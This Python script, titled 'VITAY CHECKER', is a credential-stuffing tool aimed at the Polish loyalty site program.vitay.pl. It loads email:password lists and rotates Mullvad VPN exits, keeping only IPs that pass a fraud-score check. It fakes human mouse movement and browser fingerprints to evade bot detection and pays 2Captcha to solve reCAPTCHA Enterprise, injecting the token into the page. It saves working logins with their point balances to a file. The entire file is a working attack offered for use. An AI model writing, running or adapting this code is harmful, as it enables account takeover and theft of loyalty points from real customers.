import os
import random
import re
import subprocess
import time
from pathlib import Path
from typing import List, Optional, Tuple
from urllib.parse import urlparse, parse_qs

import requests
from dotenv import load_dotenv
from patchright.sync_api import sync_playwright, Browser, BrowserContext, Page, Response
from twocaptcha import TwoCaptcha

load_dotenv()

TWOCAPTCHA_API_KEY = os.getenv("2CAPTCHA_KEY", "")
IPQS_API_KEY = os.getenv("IPQS_KEY", "")

LOGIN_URL = "https://program.vitay.pl/logowanie.html"
HOME_URL = "https://program.vitay.pl/"
POINTS_URL = "https://program.vitay.pl/moje-konto.html"

INPUT_EMAIL = "#tbLogin"
INPUT_PASSWORD = "#tbPassword"
SUBMIT_BUTTON = 'input[type="submit"][value="Zaloguj"]'
ERROR_MESSAGE = "#ctl00_ctl00_cphMain_cphMain_divErrorMessage"
POINTS_TOPBAR = "#spanUserPoints"
POINTS_BIG = "div.points"

HEADLESS = True
SLOW_MO = 30
VIEWPORT = {"width": 1920, "height": 1400}

MAX_ATTEMPTS = 3
MAX_IP_TRIES = 3
TOKEN_WAIT_MS = 4000
TOKEN_POLL_MS = 250

COUNTRY_SCORES = {
    "fi": 0.85, "nl": 0.85,
    "pl": 0.50, "de": 0.50, "cz": 0.50, "sk": 0.50,
    "ch": 0.50, "at": 0.50, "se": 0.50, "dk": 0.50,
    "be": 0.35, "fr": 0.35, "it": 0.35, "es": 0.35, "gb": 0.35,
    "ie": 0.30, "pt": 0.30, "ro": 0.30, "hu": 0.30, "lv": 0.30,
    "ee": 0.30, "bg": 0.30, "gr": 0.30, "hr": 0.30, "si": 0.30, "rs": 0.30,
}
EUROPEAN_LOCATIONS = list(COUNTRY_SCORES.keys())
PRIORITY_COUNTRIES = {"fi", "nl", "pl"}
COUNTRY_STATS = {c: {"ok": 0, "try": 0} for c in EUROPEAN_LOCATIONS}

_last_location: Optional[str] = None
_last_ip: Optional[str] = None

KILL_COOKIE_SCRIPT = """
(() => {
    try {
        document.cookie = "CookieConsent={stamp:'abc123',necessary:true,preferences:true,statistics:true,marketing:true,method:'implied',ver:1,utc:1700000000,region:'pl'};path=/;domain=.vitay.pl;max-age=31536000";
        document.cookie = "CookieConsent={stamp:'abc123',necessary:true,preferences:true,statistics:true,marketing:true,method:'implied',ver:1,utc:1700000000,region:'pl'};path=/;max-age=31536000";
    } catch(e) {}
    const kill = () => {
        ['CybotCookiebotDialog','CybotCookiebotDialogBodyUnderlay','CybotCookiebotDialogBody','onetrust-banner-sdk','onetrust-consent-sdk'].forEach(id => {
            const el = document.getElementById(id); if (el) el.remove();
        });
        document.querySelectorAll('[id*="Cookiebot"],[id*="cookie-banner"],[id*="cookie-consent"],[class*="cookie-banner"],[class*="cookie-consent"]').forEach(el => {
            try { el.remove(); } catch(e) {}
        });
    };
    const start = () => { kill(); new MutationObserver(kill).observe(document.documentElement, {childList: true, subtree: true}); setInterval(kill, 200); };
    document.readyState === 'loading' ? document.addEventListener('DOMContentLoaded', start) : start();
})();
"""


def run_mullvad(args: List[str], timeout: int = 20) -> Tuple[bool, str]:
    try:
        r = subprocess.run(["mullvad"] + args, capture_output=True, text=True, timeout=timeout)
        return r.returncode == 0, ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception as e:
        return False, str(e)


def login_mullvad(account: str) -> bool:
    ok, out = run_mullvad(["account", "login", account])
    if not ok:
        ok2, info = run_mullvad(["account", "get"])
        if ok2 and account in info:
            print("[INFO] Mullvad: już zalogowany")
            return True
        print(f"[ERROR] Mullvad: {out[:100]}")
        return False
    print("[INFO] Mullvad: zalogowany")
    return True


def fetch_mullvad_info() -> Optional[dict]:
    try:
        r = requests.get("https://am.i.mullvad.net/json", timeout=8)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def fetch_ipqs(ip: str) -> Optional[dict]:
    if not IPQS_API_KEY:
        return None
    try:
        url = f"https://ipqualityscore.com/api/json/ip/{IPQS_API_KEY}/{ip}"
        r = requests.get(url, params={"strictness": 1, "fast": 1}, timeout=8)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def classify_ip(data: Optional[dict]) -> Tuple[bool, str]:
    if not data:
        return True, "no-ipqs"
    if data.get("recent_abuse") is True:
        return False, f"abuse={data.get('fraud_score', '?')}"
    if data.get("bot_status") is True:
        return False, f"bot={data.get('fraud_score', '?')}"
    fs = data.get("fraud_score", 0) or 0
    if fs >= 75:
        return False, f"score={fs}"
    return True, f"score={fs}"


def should_check_ipqs(country: Optional[str]) -> bool:
    if not IPQS_API_KEY:
        return False
    return (country or "").lower() not in PRIORITY_COUNTRIES


def pick_country(exclude: Optional[str] = None) -> str:
    last = exclude or _last_location
    priority_pool = [
        c for c in PRIORITY_COUNTRIES
        if COUNTRY_SCORES.get(c, 0) >= 0.5 and c != last
    ]
    if priority_pool and random.random() < 0.70:
        return random.choice(priority_pool)

    pool = [c for c in EUROPEAN_LOCATIONS if c != last]
    if not pool:
        pool = EUROPEAN_LOCATIONS
    weights = [COUNTRY_SCORES.get(c, 0.1) for c in pool]
    return random.choices(pool, weights=weights, k=1)[0]


def switch_vpn() -> Tuple[bool, Optional[str], Optional[str]]:
    global _last_location, _last_ip

    loc = pick_country()
    before_ip = _last_ip

    ok, _ = run_mullvad(["relay", "set", "location", loc])
    if not ok and loc != "pl":
        ok, _ = run_mullvad(["relay", "set", "location", "pl"])
        if ok:
            loc = "pl"
    if not ok:
        return False, None, None

    run_mullvad(["disconnect"])
    time.sleep(0.8)
    run_mullvad(["connect"])

    connected = False
    for _ in range(20):
        time.sleep(0.4)
        ok, status = run_mullvad(["status"])
        if ok and "Connected" in status:
            connected = True
            break

    if not connected:
        return False, None, None

    for _ in range(4):
        info = fetch_mullvad_info()
        if info and info.get("mullvad_exit_ip"):
            after_ip = info.get("ip")
            country = info.get("country", "?")
            if not before_ip or after_ip != before_ip:
                _last_location = loc
                _last_ip = after_ip
                return True, after_ip, country
        time.sleep(0.6)

    return False, None, None


def bump_country_score(country: Optional[str], delta: float):
    if country and country in COUNTRY_SCORES:
        COUNTRY_SCORES[country] = max(0.0, min(1.0, COUNTRY_SCORES[country] + delta))


def bump_country_stat(country: Optional[str], ok: bool):
    if country and country in COUNTRY_STATS:
        COUNTRY_STATS[country]["try"] += 1
        if ok:
            COUNTRY_STATS[country]["ok"] += 1


def find_bframe(page: Page):
    for frame in page.frames:
        if "bframe" in frame.url:
            return frame
    return None


def wait_for_captcha(page: Page) -> bool:
    try:
        page.wait_for_selector(".g-recaptcha iframe", state="visible", timeout=15000)
        page.wait_for_timeout(700)
        return True
    except Exception:
        return False


def human_move_and_hover(page: Page, tx: float, ty: float):
    sx, sy = random.randint(100, 1200), random.randint(100, 700)
    page.mouse.move(sx, sy)
    time.sleep(random.uniform(0.15, 0.3))
    ox = tx + random.uniform(-25, 25) * random.choice([-1, 1])
    oy = ty + random.uniform(-12, 12) * random.choice([-1, 1])
    steps = random.randint(18, 28)
    for i in range(steps):
        t = i / steps
        ease = t * t * (3 - 2 * t)
        page.mouse.move(
            sx + (ox - sx) * ease + random.uniform(-5, 5),
            sy + (oy - sy) * ease + random.uniform(-3, 3),
        )
        time.sleep(random.uniform(0.006, 0.015))
    page.mouse.move(tx + random.uniform(-2, 2), ty + random.uniform(-2, 2))
    time.sleep(random.uniform(0.3, 0.6))


def click_checkbox(page: Page) -> bool:
    try:
        iframe = page.locator(".g-recaptcha iframe").first
        if iframe.count() == 0:
            return False
        box = iframe.bounding_box()
        if not box:
            return False
        tx, ty = box["x"] + 28, box["y"] + 28
        human_move_and_hover(page, tx, ty)
        page.mouse.click(tx + random.uniform(-1, 1), ty + random.uniform(-1, 1))
        return True
    except Exception:
        return False


def get_response(page: Page) -> str:
    try:
        return page.evaluate(
            """() => {
                try {
                    if (window.grecaptcha?.enterprise?.getResponse) return window.grecaptcha.enterprise.getResponse() || '';
                    if (window.grecaptcha?.getResponse) return window.grecaptcha.getResponse() || '';
                } catch(e) {}
                return document.getElementById('g-recaptcha-response')?.value || '';
            }""",
            isolated_context=False,
        ) or ""
    except Exception:
        return ""


def wait_for_token(page: Page, timeout_ms: int = TOKEN_WAIT_MS, poll_ms: int = TOKEN_POLL_MS) -> str:
    attempts = timeout_ms // poll_ms
    start = time.time()
    for _ in range(attempts):
        tok = get_response(page)
        if tok and len(tok) > 100:
            elapsed = int((time.time() - start) * 1000)
            print(f"[INFO]   checkbox → token {len(tok)}z ({elapsed}ms)")
            return tok
        page.wait_for_timeout(poll_ms)
    print(f"[WARN]   checkbox → brak tokenu ({timeout_ms}ms)")
    return ""


def extract_s(page: Page) -> Optional[str]:
    for frame in page.frames:
        if "recaptcha/enterprise/anchor" in frame.url:
            qs = parse_qs(urlparse(frame.url).query)
            if qs.get("s"):
                return qs["s"][0]
    return None


def solve_2captcha(page: Page) -> Optional[str]:
    try:
        widget = page.locator(".g-recaptcha").first
        sitekey = widget.get_attribute("data-sitekey")
        action = widget.get_attribute("data-action") or "login"
        if not sitekey:
            return None
        ua = re.sub(r"HeadlessChrome?/[\d.]+", "Chrome/128.0.0.0", page.evaluate("navigator.userAgent"))
        kwargs = dict(sitekey=sitekey, url=page.url, enterprise=1, action=action, userAgent=ua, invisible=0)
        s = extract_s(page)
        if s:
            kwargs["enterprisePayload"] = {"s": s}
        print("[INFO]   2Captcha → wysyłanie...")
        t0 = time.time()
        result = TwoCaptcha(TWOCAPTCHA_API_KEY).recaptcha(**kwargs)
        token = result.get("code")
        if token and len(token) > 100:
            elapsed = int((time.time() - t0))
            print(f"[INFO]   2Captcha → token {len(token)}z ({elapsed}s)")
            return token
        print(f"[ERROR]  2Captcha: {result.get('error_text', result)}")
        return None
    except Exception as e:
        print(f"[ERROR]  2Captcha: {type(e).__name__}: {str(e)[:100]}")
        return None


def inject_token(page: Page, token: str):
    page.evaluate(
        """(token) => {
            const f = document.getElementById('g-recaptcha-response');
            if (f) {
                f.style.display = 'block';
                f.value = token;
                f.dispatchEvent(new Event('input', {bubbles: true}));
                f.dispatchEvent(new Event('change', {bubbles: true}));
            }
            const cb = document.querySelector('.g-recaptcha')?.getAttribute('data-callback');
            if (cb && typeof window[cb] === 'function') { try { window[cb](token); } catch(e) {} }
            try {
                const cfg = window.___grecaptcha_cfg;
                if (cfg?.clients) for (const k in cfg.clients) {
                    const c = cfg.clients[k];
                    for (const cid in c) if (c[cid] && typeof c[cid].callback === 'function') {
                        try { c[cid].callback(token); } catch(e) {}
                    }
                }
            } catch(e) {}
        }""",
        token,
        isolated_context=False,
    )


def read_points(page: Page) -> Optional[str]:
    for sel in (POINTS_TOPBAR, POINTS_BIG):
        try:
            text = page.inner_text(sel, timeout=1500)
            cleaned = re.sub(r"\D", "", text)
            if cleaned:
                return cleaned
        except Exception:
            pass
    return None


def login_attempt(browser: Browser, email: str, password: str, allow_2captcha: bool, do_warmup: bool) -> Tuple[str, Optional[str], bool]:
    context: Optional[BrowserContext] = None
    page: Optional[Page] = None
    post_status: Optional[int] = None

    try:
        context = browser.new_context(
            ignore_https_errors=True,
            viewport=VIEWPORT,
            user_agent=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) "
                        "Chrome/128.0.0.0 Safari/537.36"),
            locale="pl-PL",
            timezone_id="Europe/Warsaw",
        )
        context.add_init_script(KILL_COOKIE_SCRIPT)
        try:
            context.add_cookies([{
                "name": "CookieConsent",
                "value": "{stamp:'abc123',necessary:true,preferences:true,statistics:true,marketing:true,method:'implied',ver:1,utc:1700000000,region:'pl'}",
                "domain": ".vitay.pl",
                "path": "/",
            }])
        except Exception:
            pass

        page = context.new_page()

        def on_response(resp: Response):
            nonlocal post_status
            try:
                if resp.request.method == "POST" and resp.url.startswith(LOGIN_URL):
                    post_status = resp.status
            except Exception:
                pass

        page.on("response", on_response)

        if do_warmup:
            try:
                page.goto(HOME_URL, wait_until="domcontentloaded", timeout=15000)
                page.wait_for_timeout(random.randint(700, 1300))
            except Exception:
                pass

        try:
            page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=45000)
        except Exception as e:
            return "ERROR", f"goto: {type(e).__name__}", True

        page.wait_for_timeout(400)

        for func in ("Page_ClientValidate", "grecaptcha"):
            try:
                page.wait_for_function(f"typeof {func} !== 'undefined'", timeout=8000)
            except Exception:
                pass

        page.fill(INPUT_EMAIL, email)
        page.fill(INPUT_PASSWORD, password)

        if not wait_for_captcha(page):
            return "ERROR", "captcha nie załadowała się", True

        page.evaluate("() => document.querySelector('.g-recaptcha')?.scrollIntoView({behavior: 'instant', block: 'center'})")
        page.wait_for_timeout(200)

        click_checkbox(page)
        token = wait_for_token(page)

        if not token:
            if not allow_2captcha:
                return "RETRY", "checkbox bez tokenu", True
            token = solve_2captcha(page)
            if not token:
                return "ERROR", "2Captcha nie zwróciła tokenu", False
            inject_token(page, token)
            page.wait_for_timeout(300)

        final = get_response(page)
        if len(final) < 100:
            return "ERROR", "brak tokenu przed submit", False

        try:
            with page.expect_navigation(timeout=20000):
                page.click(SUBMIT_BUTTON)
        except Exception:
            pass

        page.wait_for_timeout(1200)

        if post_status:
            print(f"[INFO]   POST {post_status} → {page.url.replace('https://', '')[:40]}")

        for sel in (ERROR_MESSAGE, "#captchaError"):
            try:
                txt = page.inner_text(sel, timeout=400)
                if txt and txt.strip():
                    print(f"[WARN]   {txt.strip()[:80]}")
            except Exception:
                pass

        pts = read_points(page)
        if pts is not None:
            return "SUCCESS", pts, False

        if "logowanie.html" not in page.url:
            try:
                page.goto(POINTS_URL, wait_until="domcontentloaded", timeout=45000)
                page.wait_for_timeout(800)
                return "SUCCESS", (read_points(page) or "N/A"), False
            except Exception:
                return "SUCCESS", "N/A", False

        return "FAIL", f"pozostał na logowaniu (POST={post_status})", False

    except Exception as e:
        return "ERROR", f"{type(e).__name__}: {str(e)[:200]}", True
    finally:
        if context:
            try:
                context.close()
            except Exception:
                pass


def login_with_retry(browser: Browser, email: str, password: str) -> Tuple[str, Optional[str], int]:
    last: Tuple[str, Optional[str]] = ("ERROR", "brak prób")
    current_country: Optional[str] = None

    for attempt in range(1, MAX_ATTEMPTS + 1):
        print(f"[INFO] Próba {attempt}/{MAX_ATTEMPTS}")

        ip_ok = False
        for ip_try in range(MAX_IP_TRIES):
            vpn_ok, ip, country = switch_vpn()
            if not vpn_ok or not ip:
                continue
            current_country = _last_location

            if should_check_ipqs(country):
                data = fetch_ipqs(ip)
                ok, reason = classify_ip(data)
            else:
                ok, reason = True, "trusted"

            marker = "✓" if ok else "✗"
            print(f"[INFO]   VPN → {country} | {ip} | {reason} {marker}")

            if ok:
                ip_ok = True
                break
            bump_country_score(current_country, -0.15)

        if not ip_ok:
            last = ("ERROR", "nie znaleziono czystego IP")
            break

        allow_2captcha = (attempt == MAX_ATTEMPTS)
        do_warmup = (attempt == 1)

        status, detail, retry = login_attempt(browser, email, password, allow_2captcha, do_warmup)

        if status == "SUCCESS":
            bump_country_score(current_country, +0.05)
            bump_country_stat(current_country, True)
            return status, detail, attempt

        last = (status, detail)
        bump_country_stat(current_country, False)

        if status == "RETRY":
            print(f"[WARN]   {detail} → retry")
            bump_country_score(current_country, -0.03)
            continue

        if status == "ERROR" and retry and attempt < MAX_ATTEMPTS:
            print(f"[WARN]   {detail} → retry")
            continue

        if attempt == MAX_ATTEMPTS:
            break

    return last[0], last[1], MAX_ATTEMPTS


def print_summary(results: List[Tuple[str, str, str, Optional[str], int, float]]):
    succ = [r for r in results if r[2] == "SUCCESS"]
    fail = [r for r in results if r[2] == "FAIL"]
    err = [r for r in results if r[2] == "ERROR"]
    total_tries = sum(r[4] for r in results)
    avg_tries = total_tries / len(results) if results else 0
    total_time = sum(r[5] for r in results)

    print("\n" + "═" * 50)
    print("PODSUMOWANIE")
    print("═" * 50)
    print(f"Konta:      {len(results)}")
    print(f"SUCCESS:    {len(succ)}")
    print(f"FAIL:       {len(fail)}")
    print(f"ERROR:      {len(err)}")
    print(f"Śr. prób:   {avg_tries:.1f}/konto")
    print(f"Czas:       {total_time/60:.1f} min")
    if succ:
        total_pts = sum(int(r[3]) for r in succ if r[3] and r[3].isdigit())
        print(f"Punkty:     {total_pts}")

    print("\nRanking krajów:")
    ranked = sorted(COUNTRY_SCORES.items(), key=lambda x: x[1], reverse=True)
    for c, s in ranked[:10]:
        st = COUNTRY_STATS[c]
        marker = "★" if c in PRIORITY_COUNTRIES else " "
        rate = (st["ok"] / st["try"] * 100) if st["try"] else 0
        print(f" {marker} {c}: {s:.2f}  ({st['ok']}/{st['try']} = {rate:.0f}%)")


def main():
    print("═" * 50)
    print("VITAY CHECKER")
    print("═" * 50 + "\n")

    if not TWOCAPTCHA_API_KEY:
        print("[ERROR] Brak 2CAPTCHA_KEY w .env")
        return
    if not IPQS_API_KEY:
        print("[WARN] Brak IPQS_KEY – score IP pominięty (FI/NL i tak trusted)")

    account = input("Numer konta Mullvad: ").strip()
    if not account or not login_mullvad(account):
        return

    try:
        accounts = []
        for line in Path("passy.txt").read_text(encoding="utf-8").splitlines():
            if ":" in line.strip():
                e, p = line.strip().split(":", 1)
                accounts.append((e.strip(), p.strip()))
    except FileNotFoundError:
        print("[ERROR] Brak passy.txt")
        return

    if not accounts:
        print("Brak kont")
        return

    print(f"[INFO] Konta: {len(accounts)}")
    print(f"[INFO] Priorytet: FI, NL (70% wyborów)\n")

    results: List[Tuple[str, str, str, Optional[str], int, float]] = []

    with sync_playwright() as p:
        browser = p.chromium.launch(
            headless=HEADLESS,
            slow_mo=SLOW_MO,
            args=[
                "--disable-blink-features=AutomationControlled",
                "--disable-dev-shm-usage",
                "--no-sandbox",
                f"--window-size={VIEWPORT['width']},{VIEWPORT['height']}",
            ],
        )

        for i, (email, pwd) in enumerate(accounts, 1):
            print(f"\n── Konto {i}/{len(accounts)}: {email} ──")
            t0 = time.time()
            status, detail, tries = login_with_retry(browser, email, pwd)
            elapsed = time.time() - t0
            results.append((email, pwd, status, detail, tries, elapsed))

            if status == "SUCCESS":
                print(f"[INFO]   ✓ SUCCESS | {detail} pkt | {elapsed:.1f}s")
            elif status == "FAIL":
                print(f"[FAIL]   {detail} | {elapsed:.1f}s")
            else:
                print(f"[ERROR]  {detail} | {elapsed:.1f}s")

        browser.close()

    out = []
    for email, pwd, status, detail, _, _ in results:
        if status == "SUCCESS":
            out.append(f"{email}:{pwd} | VALUE: {detail}")
        elif status == "FAIL":
            out.append(f"{email}:{pwd} | FAIL")
        else:
            out.append(f"{email}:{pwd} | ERROR")

    Path("checked.txt").write_text("\n".join(out), encoding="utf-8")

    errors = [f"{e} | {s}: {d}" for e, _, s, d, _, _ in results if s != "SUCCESS"]
    if errors:
        Path("errors.log").write_text("\n".join(errors), encoding="utf-8")

    print_summary(results)
    print(f"\n✅ Wyniki: checked.txt")


if __name__ == "__main__":
    main()
